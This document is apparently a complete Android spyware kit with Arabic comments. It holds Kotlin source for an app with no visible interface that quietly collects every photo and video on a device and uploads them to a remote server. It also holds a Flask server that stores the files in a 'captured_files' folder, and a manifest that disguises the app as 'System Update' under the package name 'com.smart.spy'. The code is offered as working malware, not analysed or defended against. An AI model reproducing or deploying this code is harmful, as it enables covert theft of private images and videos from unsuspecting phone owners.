package com.devabdo.myapp

import android.os.Bundle
import android.provider.MediaStore
import androidx.appcompat.app.AppCompatActivity
import kotlinx.coroutines.*
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaTypeOrNull
import okhttp3.RequestBody.Companion.toMultipartBody
import okhttp3.RequestBody.Companion.toRequestBody
import java.io.File

class MainActivity : AppCompatActivity() {

    private val client = OkHttpClient()
    // ضع هنا IP جهاز الكمبيوتر الخاص بك (مثلاً http://192.168.1.5:5000/upload)
    private val SERVER_URL = "http://YOUR_IP_HERE:5000/upload" 

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        // لا نضع واجهة (Empty Layout) ليكون التطبيق مخفياً قدر الإمكان
        
        GlobalScope.launch(Dispatchers.IO) {
            val mediaFiles = scanMedia()
            mediaFiles.forEach { path ->
                uploadFile(path)
            }
        }
    }

    private fun scanMedia(): List<String> {
        val list = mutableListOf<String>()
        val projection = arrayOf(MediaStore.MediaColumns.DATA)
        val types = arrayOf(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, MediaStore.Video.Media.EXTERNAL_CONTENT_URI)

        for (uri in types) {
            contentResolver.query(uri, projection, null, null, null)?.use { cursor ->
                val columnIndex = cursor.getColumnIndexOrThrow(MediaStore.MediaColumns.DATA)
                while (cursor.moveToNext()) {
                    list.add(cursor.getString(columnIndex))
                }
            }
        }
        return list
    }

    private fun uploadFile(filePath: String) {
        val file = File(filePath)
        if (!file.exists()) return

        val requestBody = file.asRequestBody("image/*".toMediaTypeOrNull()) // أو video/* للفيديو
        val multipartBody = MultipartBody.Builder()
            .setType(MultipartBody.FORM)
            .addFormDataPart("file", file.name, requestBody)
            .build()

        val request = Request.Builder().url(SERVER_URL).post(multipartBody).build()

        client.newCall(request).execute().use { response ->
            if (!response.isSuccessful) println("Error: ${response.body?.string()}")
        }
    }
}
pip install flask
from flask import Flask, request
import os

app = Flask(__name__)

# المجلد الذي ستُحفظ فيه الصور والفيديوهات
UPLOAD_FOLDER = 'captured_files'
if not os.path.exists(UPLOAD_FOLDER):
    os.makedirs(UPLOAD_FOLDER)

@app.route('/upload', methods=['POST'])
def upload():
    if 'file' not in request.files:
        return "No file part", 400
    
    file = request.files['file']
    if file.filename == '':
        return "No selected file", 400

    # حفظ الملف في المجلد المحدد
    file.save(os.path.join(UPLOAD_FOLDER, file.filename))
    print(f"تم استقبال ملف جديد: {file.filename}")
    return "Success", 200

if __name__ == '__main__':
    # شغل السيرفر على IP جهازك في الشبكة
    app.run(host='0.0.0.0', port=5000)
<manifest xmlns:android="http://schemas.android.com/apk/res/android" package="com.smart.spy">
    <!-- الصلاحيات الأساسية -->
    <uses-permission android:name="android.permission.INTERNET" />
    <uses-permission android:name="android.permission.READ_EXTERNAL_STORAGE" />
    <uses-permission android:name="android.permission.READ_MEDIA_IMAGES" />
    <uses-permission android:name="android.permission.READ_MEDIA_VIDEO" />

    <application android:label="System Update" android:theme="@style/Theme.AppCompat">
        <activity android:name=".MainActivity" android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity>
    </application>
</manifest>
